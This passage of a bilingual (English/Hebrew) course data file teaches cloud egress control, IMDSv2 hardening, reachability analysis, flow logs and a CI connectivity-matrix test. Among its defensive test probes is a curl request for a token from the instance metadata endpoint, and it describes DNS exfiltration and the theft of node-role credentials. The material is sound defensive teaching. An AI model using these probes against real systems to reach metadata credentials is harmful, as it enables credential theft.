<tr><td>AWS</td><td>IMDSv2: session token שמקבלים עם PUT, ועוד hop limit</td><td>לחייב IMDSv2 (<code>HttpTokens=required</code>), עם hop limit של 1 כדי שקונטיינרים ב-network namespace משלהם לא יגיעו אליו</td></tr>
<tr><td>Azure</td><td>דורש header של <code>Metadata: true</code>, ודוחה בקשות עם <code>X-Forwarded-For</code></td><td>Managed identity עם הרשאות מצומצמות; לחסום את ה-IP מ-Pod-ים שלא צריכים אותו</td></tr>
<tr><td>GCP</td><td>דורש header של <code>Metadata-Flavor: Google</code></td><td>GKE Workload Identity Federation (metadata server לכל Pod)</td></tr>
</table>
<p>ב-Kubernetes, חוסמים את זה גם ברמת הרשת ל-Pod-ים רגילים, ונותנים להם זהות משלהם במקום (IRSA או EKS Pod Identity, Azure Workload Identity, GKE Workload Identity):</p>
<pre>apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata: { name: deny-metadata, namespace: shop }
spec:
  podSelector: {}
  policyTypes: [Egress]
  egress:
  - to:
    - ipBlock:
        cidr: 0.0.0.0/0
        except: [169.254.169.254/32]</pre>
<p>ה-policy הזה לבד מאפשר כל egress אחר (משלבים אותו עם ה-policies האמיתיים של ה-egress שלך); התפקיד שלו הוא ה-<code>except</code>. כאן עדיף CRDs ברמת ה-cluster (GlobalNetworkPolicy של Calico, CiliumClusterwideNetworkPolicy), כי בעלים של namespace לא יכול לשכוח אותם.</p>`
        )
      },
      {
        h: T("Prove it: the exit list, tested", "להוכיח שזה עובד: רשימת היציאות, בבדיקה"),
        body: T(
          `<p>From a production workload (a probe Pod with the app's labels, or the app container itself):</p>
<pre># allowed destination                                         MUST SUCCEED
$ curl -s -o /dev/null -w '%{http_code}\\n' -m 5 https://api.stripe.com/v1
401                                   # reached Stripe (401 = no API key, that's fine)

# random internet destination                                  MUST FAIL
$ curl -sS -m 5 https://example.org
curl: (35) OpenSSL SSL_connect: Connection reset by peer   # firewall reset (or a timeout)

# direct DNS to a public resolver                              MUST FAIL
$ dig @8.8.8.8 +time=2 +tries=1 example.org
;; communications error to 8.8.8.8#53: timed out

# a blocked domain through the official resolver               MUST FAIL (NXDOMAIN)
$ dig +short not-on-the-list.example.net ; echo "rc=$?"

# metadata endpoint from an ordinary Pod                       MUST FAIL
$ curl -s -m 2 -X PUT http://169.254.169.254/latest/api/token \\
    -H 'X-aws-ec2-metadata-token-ttl-seconds: 60' ; echo "rc=$?"
rc=28                                 # timeout: blocked by policy / hop limit</pre>
<p>Then confirm the denials were <em>seen</em>: the egress firewall's alert log should show the <code>example.org</code> attempt, and the DNS firewall log should show the blocked query. A denial nobody can see is half a control.</p>`,
          `<p>מתוך workload של פרודקשן (Pod בדיקה עם ה-labels של האפליקציה, או הקונטיינר של האפליקציה עצמו):</p>
<pre># allowed destination                                         MUST SUCCEED
$ curl -s -o /dev/null -w '%{http_code}\\n' -m 5 https://api.stripe.com/v1
401                                   # reached Stripe (401 = no API key, that's fine)

# random internet destination                                  MUST FAIL
$ curl -sS -m 5 https://example.org
curl: (35) OpenSSL SSL_connect: Connection reset by peer   # firewall reset (or a timeout)

# direct DNS to a public resolver                              MUST FAIL
$ dig @8.8.8.8 +time=2 +tries=1 example.org
;; communications error to 8.8.8.8#53: timed out

# a blocked domain through the official resolver               MUST FAIL (NXDOMAIN)
$ dig +short not-on-the-list.example.net ; echo "rc=$?"

# metadata endpoint from an ordinary Pod                       MUST FAIL
$ curl -s -m 2 -X PUT http://169.254.169.254/latest/api/token \\
    -H 'X-aws-ec2-metadata-token-ttl-seconds: 60' ; echo "rc=$?"
rc=28                                 # timeout: blocked by policy / hop limit</pre>
<p>אחר כך מוודאים שהחסימות <em>נראו</em>: ב-alert log של ה-egress firewall צריך להופיע הניסיון ל-<code>example.org</code>, וב-log של ה-DNS firewall צריכה להופיע השאילתה שנחסמה. חסימה שאף אחד לא רואה היא חצי בקרה.</p>`
        )
      }
    ],
    diagram: `  [pod] --dns--> [resolver + DNS firewall] --allowlist only--> internet DNS
    |  X--> 8.8.8.8:53 (blocked at L4)
    |  X--> 169.254.169.254 (NetworkPolicy except + IMDSv2 hop limit 1)
    +--443--> [egress firewall / proxy: SNI allowlist] --> [NAT] --> api.stripe.com
                    |  example.org -> reset + alert log
  private endpoints (step 5) for cloud APIs: never through the internet at all`,
    handsOn: [
      { cmd: "curl -sS -m 5 https://example.org ; curl -s -o /dev/null -w '%{http_code}\\n' -m 5 https://api.stripe.com/v1", what: T("From a workload: the random site must fail, the allowlisted API must answer (any HTTP code proves the path).", "מתוך workload: האתר האקראי חייב להיכשל, וה-API שב-allowlist חייב לענות (כל קוד HTTP מוכיח את המסלול).") },
      { cmd: "aws ec2 describe-instances --query 'Reservations[].Instances[].[InstanceId,MetadataOptions.HttpTokens,MetadataOptions.HttpPutResponseHopLimit]' --output table", what: T("Find instances still allowing IMDSv1 (HttpTokens=optional) or with hop limit > 1.", "למצוא instances שעדיין מאפשרים IMDSv1 (HttpTokens=optional) או עם hop limit גדול מ-1.") },
      { cmd: "aws ec2 modify-instance-metadata-options --instance-id i-0abc --http-tokens required --http-put-response-hop-limit 1", what: T("Enforce IMDSv2 with hop limit 1 on an instance (test first: some agents in containers rely on metadata).", "לאכוף IMDSv2 עם hop limit של 1 על instance (קודם לבדוק: יש agents בקונטיינרים שמסתמכים על ה-metadata).") },
      { cmd: "dig @8.8.8.8 +time=2 +tries=1 example.org", what: T("Must time out from workloads: DNS must only go through your filtered resolver.", "חייב להיגמר ב-timeout מתוך workloads: DNS צריך לעבור רק דרך ה-resolver המסונן שלך.") }
    ],
    mnemonic: T(
      "\"Tools, call home, carry out\": every attack needs egress. One exit, by name, logged; DNS is an exit too; 169.254.169.254 is the master key.",
      "\"כלים, להתקשר הביתה, להוציא\": כל התקפה צריכה egress. יציאה אחת, לפי שם, עם לוג; גם DNS היא יציאה; ו-169.254.169.254 הוא המפתח הראשי."
    ),
    pitfalls: [
      T("Filtering HTTPS egress but leaving DNS open to any resolver: DNS tunneling walks right through.", "לסנן egress של HTTPS ולהשאיר DNS פתוח לכל resolver: DNS tunneling עובר ישר דרכו."),
      T("Allowlisting by IP for SaaS endpoints behind CDNs. The IPs change and the rule either breaks the app or allows half the internet.", "לעשות allowlist לפי IP ל-endpoints של SaaS שמאחורי CDNs. כתובות ה-IP משתנות, והחוק או שובר את האפליקציה או מאפשר חצי אינטרנט."),
      T("Requiring IMDSv2 but leaving hop limit 2 on nodes where Pods don't need instance credentials: Pods can still fetch the node role's keys.", "לחייב IMDSv2 ולהשאיר hop limit של 2 על nodes שבהם ה-Pod-ים לא צריכים את ה-credentials של ה-instance: ה-Pod-ים עדיין יכולים למשוך את המפתחות של ה-role של ה-node."),
      T("Blocking egress without logging denials. You lose the best detection signal and can't debug what the app needed.", "לחסום egress בלי לרשום את החסימות ללוג. מאבדים את סיגנל הזיהוי הכי טוב, ואי אפשר לדבג מה האפליקציה הייתה צריכה.")
    ],
    interview: [
      {
        q: T("How do you stop data exfiltration from a compromised Pod?", "איך עוצרים הוצאת data מ-Pod פרוץ?"),
        a: T("Layers: default-deny egress NetworkPolicy with explicit allows; an FQDN allowlist at an egress firewall or proxy for internet destinations; private endpoints with endpoint policies for cloud services so even S3 only reaches our buckets; DNS forced through a resolver with a DNS firewall and query logging; metadata endpoint blocked and workload identity with least privilege. Then alert on denied egress and unusual DNS volume.", "בשכבות: NetworkPolicy של default deny ל-egress עם allows מפורשים; allowlist של FQDNs ב-egress firewall או ב-proxy ליעדים באינטרנט; private endpoints עם endpoint policies לשירותי הענן, כך שאפילו S3 מגיע רק ל-buckets שלנו; DNS שעובר בכוח דרך resolver עם DNS firewall ו-query logging; חסימה של ה-metadata endpoint וזהות workload עם least privilege. ואז מתריעים על egress שנחסם ועל נפח DNS חריג.")
      },
      {
        q: T("Why does IMDSv2 with a hop limit of 1 protect against container and SSRF attacks?", "למה IMDSv2 עם hop limit של 1 מגן מפני התקפות מקונטיינרים ומ-SSRF?"),
        a: T("IMDSv2 needs a PUT to get a session token, which most SSRF bugs (simple GETs) can't do, and it rejects requests carrying X-Forwarded-For. The token response has IP TTL equal to the hop limit; with 1, it can't survive the extra hop into a container's network namespace, so Pods on bridge networking don't get it.", "IMDSv2 דורש PUT כדי לקבל session token, ורוב באגי ה-SSRF (בקשות GET פשוטות) לא יכולים לעשות את זה, והוא דוחה בקשות שנושאות X-Forwarded-For. לתשובה עם ה-token יש IP TTL ששווה ל-hop limit; עם 1, היא לא שורדת את ה-hop הנוסף לתוך ה-network namespace של קונטיינר, אז Pod-ים על bridge networking לא מקבלים אותה.")
      }
    ],
    quiz: [
      {
        q: T("Your workloads have no internet route, yet a security tool reports data leaving via long random subdomains of one domain. What channel is it?", "ל-workloads שלך אין route לאינטרנט, ובכל זאת כלי אבטחה מדווח על data שיוצא דרך subdomains ארוכים ואקראיים של domain אחד. איזה ערוץ זה?"),
        options: [T("ICMP tunneling", "ICMP tunneling"), T("DNS exfiltration through the VPC resolver", "הוצאת data דרך DNS, דרך ה-resolver של ה-VPC"), T("ARP spoofing", "ARP spoofing"), T("VXLAN leakage", "דליפה דרך VXLAN")],
        answer: 1,
        explain: T("The resolver forwards queries to the internet on your behalf. A DNS firewall with an allowlist or block rules plus query logging closes it.", "ה-resolver מעביר את השאילתות לאינטרנט בשמך. DNS firewall עם allowlist או חוקי חסימה, יחד עם query logging, סוגר את זה.")
      },
      {
        q: T("Why filter egress by FQDN (SNI/Host) instead of IP for SaaS APIs?", "למה לסנן egress לפי FQDN (SNI או Host) ולא לפי IP עבור APIs של SaaS?"),
        options: [T("It's faster", "זה מהיר יותר"), T("SaaS IPs behind CDNs change often and are shared, so IP rules are either fragile or far too broad", "כתובות ה-IP של SaaS מאחורי CDNs משתנות הרבה ומשותפות, אז חוקי IP הם או שבירים או רחבים מדי"), T("IPs are encrypted", "כתובות IP מוצפנות"), T("Firewalls can't read IPs", "Firewalls לא יודעים לקרוא כתובות IP")],
        answer: 1,
        explain: T("Names are stable, IPs aren't. Name-based rules keep the allowlist short and correct.", "שמות יציבים, כתובות IP לא. חוקים לפי שם שומרים על allowlist קצר ונכון.")
      },
      {
        q: T("What does setting the IMDSv2 hop limit to 1 achieve on a Kubernetes node?", "מה ההשפעה של hop limit של 1 ב-IMDSv2 על node של Kubernetes?"),
        options: [T("Faster metadata responses", "תשובות metadata מהירות יותר"), T("Pods in their own network namespace can't receive the token, so they can't read the node role's credentials", "Pod-ים ב-network namespace משלהם לא יכולים לקבל את ה-token, אז הם לא יכולים לקרוא את ה-credentials של ה-role של ה-node"), T("Disables metadata entirely", "מכבה את ה-metadata לגמרי"), T("Enables IMDSv1", "מפעיל IMDSv1")],
        answer: 1,
        explain: T("The token response's TTL expires after one hop. The node itself (and hostNetwork Pods) still work, so give ordinary Pods their own identity (IRSA / Pod Identity).", "ה-TTL של התשובה עם ה-token נגמר אחרי hop אחד. ה-node עצמו (ו-Pod-ים עם hostNetwork) עדיין עובדים, אז נותנים ל-Pod-ים רגילים זהות משלהם (IRSA או Pod Identity).")
      }
    ],
    related: ["iso-5-private-access", "iso-4-k8s-networkpolicy", "net-dns", "net-nat-conntrack", "pr-network-isolation-deep", "cloud-aws-iam-deep"]
  });

  // ------------------------------------------------------------------ iso-8: prove it
  INFRA.lessons.push({
    id: "iso-8-prove-it",
    track: "networking",
    order: 148,
    icon: "🧪",
    level: 3,
    minutes: 17,
    title: T("Isolation step 8: prove it (reachability analysis, flow logs, probes, policy-as-code)", "בידוד שלב 8: להוכיח (ניתוח reachability, flow logs, probes, policy-as-code)"),
    tldr: T(
      "Isolation you don't test drifts open. Combine four kinds of evidence: static analysis of the config (Reachability / Network Access Analyzer, Network Watcher, Connectivity Tests), live probes from the wrong side (nc, nmap, curl in CI), flow logs that show what really happened, and policy-as-code that blocks a bad change before it merges. Then run it continuously.",
      "בידוד שלא בודקים נפתח עם הזמן. משלבים ארבעה סוגי ראיות: ניתוח סטטי של הקונפיגורציה (Reachability ו-Network Access Analyzer, Network Watcher, Connectivity Tests), בדיקות חיות מהצד הלא נכון (nc, nmap, curl ב-CI), flow logs שמראים מה באמת קרה, ו-policy-as-code שחוסם שינוי רע לפני שהוא נכנס. ואז מריצים את זה כל הזמן."
    ),
    analogy: T(
      "A bank vault is proven four ways: the architect's drawings are reviewed (static analysis), a red team tries the door every month (probes), cameras record who actually came in (flow logs), and no contractor may change a wall without a signed plan (policy-as-code). Skip any one and the vault slowly becomes a rumor.",
      "כספת של בנק מוכחת בארבע דרכים: בודקים את התוכניות של האדריכל (ניתוח סטטי), צוות אדום מנסה את הדלת כל חודש (probes), מצלמות מתעדות מי באמת נכנס (flow logs), ואף קבלן לא משנה קיר בלי תוכנית חתומה (policy-as-code). מדלגים על אחד מהם, והכספת הופכת לאט לשמועה."
    ),
    sections: [
      {
        h: T("Static analysis: the cloud does the math", "ניתוח סטטי: הענן עושה את המתמטיקה"),
        body: T(
          `<p>Cloud analyzers read your routes, SGs, NACLs, endpoints and TGWs and compute whether a path <em>could</em> exist, without sending a packet. They prove negatives that probes can't ("no path from any dev ENI to any prod DB").</p>
<pre># AWS Reachability Analyzer: one specific path
$ aws ec2 create-network-insights-path --source eni-0dev123 --destination eni-0proddb \\
    --protocol tcp --destination-port 5432 \\
    --query NetworkInsightsPath.NetworkInsightsPathId --output text
nip-0a1b2c3d
$ aws ec2 start-network-insights-analysis --network-insights-path-id nip-0a1b2c3d
$ aws ec2 describe-network-insights-analyses --network-insights-path-id nip-0a1b2c3d \\
    --query 'NetworkInsightsAnalyses[0].[Status,NetworkPathFound,Explanations[0].ExplanationCode]'
[ "succeeded", false, "NO_ROUTE_TO_DESTINATION" ]      # isolation holds</pre>
<ul>
<li><strong>AWS Network Access Analyzer</strong> answers questions about <em>all</em> paths: "find every path from the internet gateway to anything outside the public subnets", "find every path from dev VPCs to prod VPCs". Each finding is a concrete path you can fix.</li>
<li><strong>Azure Network Watcher</strong>: <code>az network watcher test-ip-flow</code> tells you whether a specific 5-tuple is allowed and which NSG rule decided; Connection troubleshoot tests real connectivity from a VM.</li>
<li><strong>GCP Connectivity Tests</strong>: <code>gcloud network-management connectivity-tests create</code> traces a path through firewall rules, routes and peering.</li>
</ul>
<pre>$ az network watcher test-ip-flow -g rg-prod --vm vm-web-1 --direction Inbound \\
    --protocol TCP --local 10.30.1.4:1433 --remote 10.30.2.9:50000
{ "access": "Deny", "ruleName": "securityRules/DenyVnetInBound" }</pre>`,
          `<p>Analyzers של הענן קוראים את ה-routes, ה-SGs, ה-NACLs, ה-endpoints וה-TGWs שלך, ומחשבים אם מסלול <em>יכול</em> להתקיים, בלי לשלוח packet. הם מוכיחים שלילות ש-probes לא יכולים להוכיח ("אין מסלול מאף ENI של dev לאף DB של prod").</p>
<pre># AWS Reachability Analyzer: one specific path
$ aws ec2 create-network-insights-path --source eni-0dev123 --destination eni-0proddb \\
    --protocol tcp --destination-port 5432 \\
    --query NetworkInsightsPath.NetworkInsightsPathId --output text
nip-0a1b2c3d
$ aws ec2 start-network-insights-analysis --network-insights-path-id nip-0a1b2c3d
$ aws ec2 describe-network-insights-analyses --network-insights-path-id nip-0a1b2c3d \\
    --query 'NetworkInsightsAnalyses[0].[Status,NetworkPathFound,Explanations[0].ExplanationCode]'
[ "succeeded", false, "NO_ROUTE_TO_DESTINATION" ]      # isolation holds</pre>
<ul>
<li><strong>AWS Network Access Analyzer</strong> עונה על שאלות לגבי <em>כל</em> המסלולים: "תמצא כל מסלול מה-internet gateway לכל דבר מחוץ ל-subnets הציבוריים", "תמצא כל מסלול מ-VPC-ים של dev ל-VPC-ים של prod". כל ממצא הוא מסלול קונקרטי שאפשר לתקן.</li>
<li><strong>Azure Network Watcher</strong>: <code>az network watcher test-ip-flow</code> אומר לך אם 5-tuple מסוים מותר, ואיזה חוק NSG החליט; Connection troubleshoot בודק קישוריות אמיתית מ-VM.</li>
<li><strong>GCP Connectivity Tests</strong>: <code>gcloud network-management connectivity-tests create</code> עוקב אחרי מסלול דרך חוקי firewall, routes ו-peering.</li>
</ul>
<pre>$ az network watcher test-ip-flow -g rg-prod --vm vm-web-1 --direction Inbound \\
    --protocol TCP --local 10.30.1.4:1433 --remote 10.30.2.9:50000
{ "access": "Deny", "ruleName": "securityRules/DenyVnetInBound" }</pre>`
        )
      },
      {
        h: T("Flow logs: what really happened", "Flow logs: מה באמת קרה"),
        body: T(
          `<p>Analyzers say what's possible; <strong>flow logs</strong> say what happened. AWS VPC Flow Logs, Azure VNet flow logs (the successor to NSG flow logs, which are being retired), GCP VPC Flow Logs, and Hubble or Calico flow logs inside clusters.</p>
<pre># AWS VPC flow log, default format
# version account eni srcaddr dstaddr srcport dstport proto packets bytes start end action status
2 123456789012 eni-0proddb 10.40.3.17 10.20.64.10 51544 5432 6 3 180 1733821200 1733821260 REJECT OK
2 123456789012 eni-0proddb 10.20.17.5 10.20.64.10 40112 5432 6 42 9031 1733821200 1733821260 ACCEPT OK</pre>
<p>The first line is gold: something in <code>10.40.x</code> (the dev range) tried the prod DB, and was rejected. Isolation held, but <em>why is dev trying</em>? Misconfigured service, or someone exploring.</p>
<p>Three queries every team should have saved (Athena / Log Analytics / BigQuery):</p>
<ul>
<li><strong>REJECTs into data subnets</strong>, grouped by source: misconfigurations and probing.</li>
<li><strong>ACCEPTs from unexpected sources</strong>: any accepted flow into data subnets from outside the app range is a policy gap.</li>
<li><strong>New external destinations</strong>: accepted egress to IPs never seen in the last 30 days.</li>
</ul>
<blockquote>⚠️ Production tip: flow logs are sampled/aggregated (AWS: 1-minute or 10-minute windows) and don't show payloads or hostnames. They prove reachability, not intent. Combine them with DNS query logs (step 7) to see <em>names</em>.</blockquote>`,
          `<p>Analyzers אומרים מה אפשרי; <strong>flow logs</strong> אומרים מה קרה. VPC Flow Logs ב-AWS, VNet flow logs ב-Azure (היורשים של NSG flow logs, שיוצאים משימוש), VPC Flow Logs ב-GCP, ו-flow logs של Hubble או Calico בתוך clusters.</p>
<pre># AWS VPC flow log, default format
# version account eni srcaddr dstaddr srcport dstport proto packets bytes start end action status
2 123456789012 eni-0proddb 10.40.3.17 10.20.64.10 51544 5432 6 3 180 1733821200 1733821260 REJECT OK
2 123456789012 eni-0proddb 10.20.17.5 10.20.64.10 40112 5432 6 42 9031 1733821200 1733821260 ACCEPT OK</pre>
<p>השורה הראשונה היא זהב: משהו בטווח <code>10.40.x</code> (הטווח של dev) ניסה להגיע ל-DB של prod, ונדחה. הבידוד החזיק, אבל <em>למה dev מנסה</em>? שירות עם קונפיגורציה שגויה, או מישהו שמסתובב.</p>
<p>שלוש שאילתות שכל צוות צריך לשמור (Athena, Log Analytics או BigQuery):</p>
<ul>
<li><strong>REJECTs לתוך subnets של data</strong>, מקובצים לפי מקור: קונפיגורציות שגויות וגישושים.</li>
<li><strong>ACCEPTs ממקורות לא צפויים</strong>: כל flow שהתקבל לתוך subnets של data מחוץ לטווח של האפליקציה הוא חור ב-policy.</li>
<li><strong>יעדים חיצוניים חדשים</strong>: egress שהתקבל לכתובות IP שלא נראו ב-30 הימים האחרונים.</li>
</ul>
<blockquote>⚠️ טיפ לפרודקשן: flow logs מצטברים בחלונות זמן (ב-AWS חלונות של דקה או 10 דקות) ולא מראים payloads או hostnames. הם מוכיחים reachability, לא כוונה. משלבים אותם עם DNS query logs (שלב 7) כדי לראות <em>שמות</em>.</blockquote>`
        )
      },
      {
        h: T("Policy-as-code and continuous probes", "Policy-as-code ו-probes רציפים"),
        body: T(
          `<p>Analyzers and logs find problems after deploy. <strong>Policy-as-code</strong> stops them at review time:</p>
<pre># OPA / Conftest on a Terraform plan (rego, excerpt)
package network
deny contains msg if {
  r := input.resource_changes[_]
  r.type == "aws_vpc_security_group_ingress_rule"
  r.change.after.cidr_ipv4 == "0.0.0.0/0"
  not startswith(r.change.after.security_group_id, "sg-publiclb")
  msg := sprintf("%s: 0.0.0.0/0 ingress on a non-LB security group", [r.address])
}

$ terraform show -json plan.out &gt; plan.json &amp;&amp; conftest test plan.json -p policy/
FAIL - plan.json - network - aws_vpc_security_group_ingress_rule.debug: 0.0.0.0/0 ingress on a non-LB security group</pre>
<p>Similar tools: Checkov and tfsec/Trivy for IaC, Kyverno or Gatekeeper in Kubernetes ("every namespace must have a default-deny NetworkPolicy", "no Service of type LoadBalancer without the internal annotation"), and cloud-native guardrails (AWS Config rules, Azure Policy, GCP Organization Policy) for drift that bypasses Terraform.</p>
<p>And keep the <strong>connectivity matrix</strong> from step 0 alive as a test suite: a scheduled job (nightly and after every network change) that runs each row from the right source and fails on any surprise.</p>
<pre># matrix.tsv: from_context   target                 port  expect
shop/app=checkout           ledger.payments        8080  allow
shop/app=random             ledger.payments        8080  deny
marketing/any               ledger.payments        8080  deny
payments/app=ledger         10.20.64.10            5432  allow
shop/app=checkout           169.254.169.254        80    deny
shop/app=checkout           example.org            443   deny</pre>`,
          `<p>Analyzers ולוגים מוצאים בעיות אחרי deploy. <strong>Policy-as-code</strong> עוצר אותן בזמן ה-review:</p>
<pre># OPA / Conftest on a Terraform plan (rego, excerpt)
package network
deny contains msg if {
  r := input.resource_changes[_]
  r.type == "aws_vpc_security_group_ingress_rule"
  r.change.after.cidr_ipv4 == "0.0.0.0/0"
  not startswith(r.change.after.security_group_id, "sg-publiclb")
  msg := sprintf("%s: 0.0.0.0/0 ingress on a non-LB security group", [r.address])
}

$ terraform show -json plan.out &gt; plan.json &amp;&amp; conftest test plan.json -p policy/
FAIL - plan.json - network - aws_vpc_security_group_ingress_rule.debug: 0.0.0.0/0 ingress on a non-LB security group</pre>
<p>כלים דומים: Checkov ו-tfsec/Trivy ל-IaC, Kyverno או Gatekeeper ב-Kubernetes ("לכל namespace חייבת להיות NetworkPolicy של default deny", "אסור Service מסוג LoadBalancer בלי ה-annotation של internal"), ומעקות מובנים של הענן (AWS Config rules, Azure Policy, GCP Organization Policy) לשינויים שעוקפים את Terraform.</p>
<p>ואת ה-<strong>connectivity matrix</strong> משלב 0 שומרים חיה בתור חבילת בדיקות: job מתוזמן (כל לילה ואחרי כל שינוי רשת) שמריץ כל שורה מהמקור הנכון ונכשל על כל הפתעה.</p>
<pre># matrix.tsv: from_context   target                 port  expect
shop/app=checkout           ledger.payments        8080  allow
shop/app=random             ledger.payments        8080  deny
marketing/any               ledger.payments        8080  deny
payments/app=ledger         10.20.64.10            5432  allow
shop/app=checkout           169.254.169.254        80    deny
shop/app=checkout           example.org            443   deny</pre>`
        )
      },
      {
        h: T("Walkthrough: audit a VPC in one afternoon", "תרגיל מלא: audit ל-VPC בצהריים אחד"),
        body: T(
          `<p>You inherit an AWS account and are asked "is prod isolated?". Work outside-in, the same order as the series:</p>
<ol>
<li><strong>Accounts (step 0)</strong>: is prod in its own account? <code>aws organizations list-accounts</code>, then list SCPs. Shared prod/dev account = finding #1.</li>
<li><strong>Routes (step 2)</strong>: dump every route table. Any data subnet with <code>0.0.0.0/0</code>? Any TGW route table shared by prod and dev? Any peering to a dev VPC?</li>
<li><strong>Public exposure</strong>: Network Access Analyzer scope "internet gateway to any ENI not in public subnets"; plus <code>describe-security-groups</code> filtered on <code>0.0.0.0/0</code>; plus RDS instances with <code>PubliclyAccessible=true</code>.</li>
<li><strong>SGs (step 3)</strong>: rules using the VPC CIDR or <code>10.0.0.0/8</code>; app SGs with unrestricted egress; unused "debug" SGs still attached.</li>
<li><strong>Cluster (step 4)</strong>: <code>kubectl get networkpolicy -A</code>; namespaces with none; CNI enforcement test in a scratch namespace.</li>
<li><strong>Private access (step 5)</strong>: do S3/ECR/STS go through endpoints? Do the endpoints have policies? Are storage accounts or buckets publicly reachable?</li>
<li><strong>L7 (step 6)</strong>: mesh in STRICT mode? Namespaces without AuthorizationPolicy? WAF in Count mode forever?</li>
<li><strong>Egress (step 7)</strong>: from a prod Pod, <code>curl https://example.org</code>. Instances with IMDSv1. DNS firewall present?</li>
<li><strong>Evidence (step 8)</strong>: flow logs enabled on all VPCs? A saved query for REJECTs into data subnets? A connectivity matrix in CI?</li>
</ol>
<p>Write findings as <strong>paths</strong>, not settings: "an attacker in the dev EKS cluster can reach prod Postgres on 5432 via TGW route table <code>tgw-rtb-shared</code> and SG rule <code>sgr-0abc</code> (allows 10.0.0.0/8)". A path tells the reader exactly what the risk is and which one change closes it.</p>`,
          `<p>קיבלת בירושה AWS account ושואלים אותך "האם prod מבודד?". עובדים מבחוץ פנימה, באותו סדר של הסדרה:</p>
<ol>
<li><strong>Accounts (שלב 0)</strong>: האם prod ב-account משלו? <code>aws organizations list-accounts</code>, ואז רשימת ה-SCPs. Account משותף ל-prod ול-dev = ממצא מספר 1.</li>
<li><strong>Routes (שלב 2)</strong>: להוציא את כל ה-route tables. יש subnet של data עם <code>0.0.0.0/0</code>? יש route table ב-TGW שמשותפת ל-prod ול-dev? יש peering ל-VPC של dev?</li>
<li><strong>חשיפה ציבורית</strong>: scope ב-Network Access Analyzer של "internet gateway לכל ENI שלא ב-subnets ציבוריים"; ועוד <code>describe-security-groups</code> עם סינון על <code>0.0.0.0/0</code>; ועוד RDS instances עם <code>PubliclyAccessible=true</code>.</li>
<li><strong>SGs (שלב 3)</strong>: חוקים שמשתמשים ב-CIDR של ה-VPC או ב-<code>10.0.0.0/8</code>; SGs של אפליקציה עם egress בלי הגבלה; SGs של "דיבאג" שכבר לא בשימוש אבל עדיין מחוברים.</li>
<li><strong>Cluster (שלב 4)</strong>: <code>kubectl get networkpolicy -A</code>; namespaces בלי אף policy; בדיקת אכיפה של ה-CNI ב-namespace זמני.</li>
<li><strong>גישה פרטית (שלב 5)</strong>: האם S3, ECR ו-STS עוברים דרך endpoints? יש ל-endpoints policies? storage accounts או buckets נגישים מהאינטרנט?</li>
<li><strong>L7 (שלב 6)</strong>: ה-mesh במצב STRICT? יש namespaces בלי AuthorizationPolicy? WAF שתקוע במצב Count לתמיד?</li>
<li><strong>Egress (שלב 7)</strong>: מתוך Pod של prod, <code>curl https://example.org</code>. Instances עם IMDSv1. יש DNS firewall?</li>
<li><strong>ראיות (שלב 8)</strong>: flow logs מופעלים בכל ה-VPC-ים? יש שאילתה שמורה ל-REJECTs לתוך subnets של data? יש connectivity matrix ב-CI?</li>
</ol>
<p>כותבים ממצאים בתור <strong>מסלולים</strong>, לא בתור הגדרות: "תוקף ב-cluster ה-EKS של dev יכול להגיע ל-Postgres של prod על 5432, דרך ה-route table של ה-TGW בשם <code>tgw-rtb-shared</code> ודרך חוק ה-SG <code>sgr-0abc</code> (שמרשה 10.0.0.0/8)". מסלול אומר לקורא בדיוק מה הסיכון, ואיזה שינוי אחד סוגר אותו.</p>`
        )
      },
      {
        h: T("Prove it: the matrix as a CI job", "להוכיח שזה עובד: ה-matrix בתור job ב-CI"),
        body: T(
          `<p>A minimal runner for the matrix: for each row, start a probe Pod with the source context, try the target, compare with the expectation. Any mismatch fails the job.</p>
<pre>#!/usr/bin/env bash
# isolation-matrix.sh: run nightly and after every network change
set -u; fail=0
while read -r ctx target port expect; do
  case "$ctx" in \\#*|"") continue ;; esac
  ns=\${ctx%%/*}; sel=\${ctx#*/}
  labels=""; [ "$sel" != "any" ] &amp;&amp; labels="--labels=$sel"
  if kubectl run "iso-$RANDOM" -n "$ns" $labels --rm -i --restart=Never --quiet \\
       --image=nicolaka/netshoot -- nc -z -w 3 "$target" "$port" &gt;/dev/null 2&gt;&amp;1
  then got=allow; else got=deny; fi
  if [ "$got" = "$expect" ]; then echo "ok   $ctx -&gt; $target:$port ($got)"
  else echo "FAIL $ctx -&gt; $target:$port expected $expect got $got"; fail=1; fi
done &lt; matrix.tsv
exit $fail</pre>
<pre>ok   shop/app=checkout -&gt; ledger.payments:8080 (allow)
ok   shop/app=random -&gt; ledger.payments:8080 (deny)
FAIL marketing/any -&gt; ledger.payments:8080 expected deny got allow
ok   shop/app=checkout -&gt; 169.254.169.254:80 (deny)</pre>
<p>That <code>FAIL</code> line is the whole point: someone added a policy that opened payments to marketing, and you found out from a test, not from an incident. Run the cloud-level equivalent (Reachability Analyzer paths or Network Access Analyzer scopes) in the same pipeline, and alert on new flow-log REJECTs into data subnets. Now isolation is a property you <em>measure</em>, not one you hope for.</p>`,
          `<p>Runner מינימלי ל-matrix: לכל שורה, מרימים Pod בדיקה עם ההקשר של המקור, מנסים להגיע ליעד, ומשווים לציפייה. כל אי-התאמה מכשילה את ה-job.</p>
<pre>#!/usr/bin/env bash
# isolation-matrix.sh: run nightly and after every network change
set -u; fail=0
while read -r ctx target port expect; do
  case "$ctx" in \\#*|"") continue ;; esac
  ns=\${ctx%%/*}; sel=\${ctx#*/}
  labels=""; [ "$sel" != "any" ] &amp;&amp; labels="--labels=$sel"
  if kubectl run "iso-$RANDOM" -n "$ns" $labels --rm -i --restart=Never --quiet \\
       --image=nicolaka/netshoot -- nc -z -w 3 "$target" "$port" &gt;/dev/null 2&gt;&amp;1
  then got=allow; else got=deny; fi
  if [ "$got" = "$expect" ]; then echo "ok   $ctx -&gt; $target:$port ($got)"
  else echo "FAIL $ctx -&gt; $target:$port expected $expect got $got"; fail=1; fi
done &lt; matrix.tsv
exit $fail</pre>
<pre>ok   shop/app=checkout -&gt; ledger.payments:8080 (allow)
ok   shop/app=random -&gt; ledger.payments:8080 (deny)
FAIL marketing/any -&gt; ledger.payments:8080 expected deny got allow
ok   shop/app=checkout -&gt; 169.254.169.254:80 (deny)</pre>
